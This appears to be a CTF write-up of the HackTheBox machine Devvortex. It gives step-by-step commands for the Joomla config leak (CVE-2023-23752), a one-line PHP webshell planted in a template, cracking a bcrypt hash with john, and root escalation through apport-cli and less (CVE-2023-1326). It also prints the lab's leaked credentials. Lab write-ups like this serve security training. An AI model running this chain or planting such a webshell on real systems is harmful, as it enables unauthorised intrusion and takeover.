---
layout: post
title:  "Devvortex"
date:   2026-12-25 11:05:47 -0500
categories: HTB-machine linux easy
tags: HTB CTF writeup nmap joomla cve-2023-23752 bcrypt apport-cli cve-2023-1326
---

{% raw %}
## Recon

I started with nmap and found two open ports.

```text
22/tcp  SSH   OpenSSH 8.2p1
80/tcp  HTTP  nginx 1.18.0
```

The web server on port 80 has a virtual host, `dev.devvortex.htb`, which is running Joomla 4.2.6.

## Foothold

Joomla 4.2.6 is affected by CVE-2023-23752. The REST API lets anyone read the site config without logging in, so I requested the application config.

```bash
curl "http://dev.devvortex.htb/api/index.php/v1/config/application?public=true"
```

The response leaks the database credentials:

```text
lewis : P4ntherg0t1n5r3c0n##
```

The same credentials work on the admin panel at `/administrator/`.

As an admin we can edit the PHP files of a template. I went to Templates, picked Cassiopeia, opened `error.php` and added a small webshell that runs whatever is in the `cmd` parameter.

```php
system($_GET["cmd"]);
```

This gives us command execution as `www-data`.

## User

Next I looked in the MySQL database. The Joomla users are stored in the `sd4fg_users` table.

```sql
SELECT username,password FROM sd4fg_users;
```

There is a bcrypt hash for the user `logan`:

```text
logan : $2y$10$IT4k5kmSGvHSO9d6M/1w0eYiB5Ne9XzArQRFJTGThNiy/yBtkIj12
```

I saved the hash to a file and cracked it with john and rockyou.

```bash
john --wordlist=rockyou.txt hash.txt
```

The password is `tequieromucho`. Now we can SSH in as `logan` and get the user flag.

```bash
ssh logan@devvortex.htb
```

## Root

I checked what `logan` can run with sudo.

```bash
sudo -l
```

```text
(ALL : ALL) /usr/bin/apport-cli
```

`apport-cli` is the tool for reading crash reports, and this one is affected by CVE-2023-1326. When we view a report, it opens in the `less` pager. Since we run it with sudo, `less` also runs as root, and `less` lets us run shell commands from inside it.

I generated a crash file first, then opened it with `apport-cli`.

```bash
sudo /usr/bin/apport-cli -c /var/crash/_usr_bin_bash.1000.crash
```

Choose `V` (View report), wait for `less` to open, then type this:

```text
!/bin/bash
```

Now we have a shell as root and can read the root flag. After that I cleaned up by restoring the original `error.php` and deleting the crash file.
{% endraw %}
